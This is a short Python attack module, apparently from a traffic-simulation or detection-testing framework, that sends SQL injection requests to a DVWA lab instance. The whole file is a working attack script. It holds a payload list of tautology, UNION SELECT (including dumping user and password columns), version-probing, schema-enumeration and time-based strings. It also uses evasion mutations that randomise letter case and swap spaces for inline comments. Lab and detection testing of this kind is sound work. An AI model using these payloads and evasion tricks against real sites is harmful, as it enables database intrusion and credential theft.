"""SQL injection against DVWA: one GET with a classic injection string in the `id` parameter per step."""
from bots.common import http

ATTACK_TYPE = "sqli"
DEFAULT_RATE = 1.0
TARGET_KEYS = ("dvwa",)
EVENTS_PER_ACTION = 1.0

PAYLOADS = ["{n}' OR '1'='1", "{n}' OR '1'='1' -- -", "{n}' UNION SELECT user,password FROM users -- -",
            "{n}' AND 1=2 UNION SELECT NULL,@@version -- -", "{n}\"", "{n}'", "{n}' ORDER BY {n} -- -",
            "{n} OR 1=1", "{n}' AND SLEEP(1) -- -", "admin' --", "{n}') OR ('a'='a",
            "{n}' UNION SELECT NULL,table_name FROM information_schema.tables#"]


def step(ctx):
    rng = ctx.rng
    payload = rng.choice(PAYLOADS).format(n=rng.randint(1, 9))
    if rng.random() < 0.3:
        payload = "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in payload)
    if rng.random() < 0.2:
        payload = payload.replace(" ", "/**/")
    http(ctx, "GET", f"{ctx.targets['dvwa']}/vulnerabilities/sqli/",
         params={"id": payload, "Submit": "Submit"}, cookies={"security": "low"})
